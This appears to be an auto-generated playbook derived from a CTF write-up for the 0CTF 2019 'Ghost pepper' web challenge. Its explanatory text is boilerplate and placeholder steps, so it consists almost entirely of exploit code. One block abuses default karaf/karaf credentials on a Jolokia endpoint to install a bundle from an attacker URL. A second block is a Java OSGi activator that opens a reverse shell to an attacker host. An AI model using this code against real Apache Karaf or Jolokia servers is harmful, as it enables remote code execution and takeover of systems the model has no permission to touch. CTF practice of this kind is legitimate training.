# Ghost pepper (web, 125p, 78 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8945232B565E04D3`
> Repository: p4-team/ctf
> Original path: 2019-03-23-0ctf-quals/web_osgi/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-03-23-0ctf-quals/web_osgi/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2019 03 23 0 CTF Quals
**Difficulty:** 

## Description

Public 2019 03 23 0 ctf quals write-up for Ghost pepper (web, 125p, 78 solved).

## Concept

Public 2019 03 23 0 ctf quals write-up for Ghost pepper (web, 125p, 78 solved).

## Objective

Reproduce the documented solution for Ghost pepper (web, 125p, 78 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```java
public static void main(String[] args) throws Exception {
    J4pClient j4pClient = J4pClient.url("http://{target_ip}:31337/jolokia/").user("karaf").password("karaf").build();
    J4pExecRequest req = new J4pExecRequest("org.apache.karaf:name=root,type=bundle", "install(java.lang.String, boolean)", "http://our.url/helloworld-1.0.0.jar", true);
    J4pExecResponse resp = j4pClient.execute(req);
    System.out.println(resp.getValue().toString());
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```java
public class Activator implements BundleActivator {

    public void start(BundleContext context) {
        try {
            try {
                String host = "our.ip";
                int port = 80;
                Socket s = new Socket(host, port);
                String cmd = "/bin/sh";
                Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
                InputStream pi = p.getInputStream(), pe = p.getErrorStream(), si = s.getInputStream();
                OutputStream po = p.getOutputStream(), so = s.getOutputStream();
                while (!s.isClosed()) {
                    while (pi.available() > 0)
                        so.write(pi.read());
                    while (pe.available() > 0)
                        so.write(pe.read());
                    while (si.available() > 0)
                        po.write(si.read());
                    so.flush();
                    po.flush();
                    Thread.sleep(50);
                }
                p.destroy();
                s.close();
            } catch (Exception e) {
                e.printStackTrace();
            }
        } catch (Exception e) {

        }
    }

    public void stop(BundleContext context) {
        System.out.println("Goodbye World!");
    }

}
```

## Source

- Repository: `p4-team/ctf`
- Path: `2019-03-23-0ctf-quals/web_osgi/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-03-23-0ctf-quals/web_osgi/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
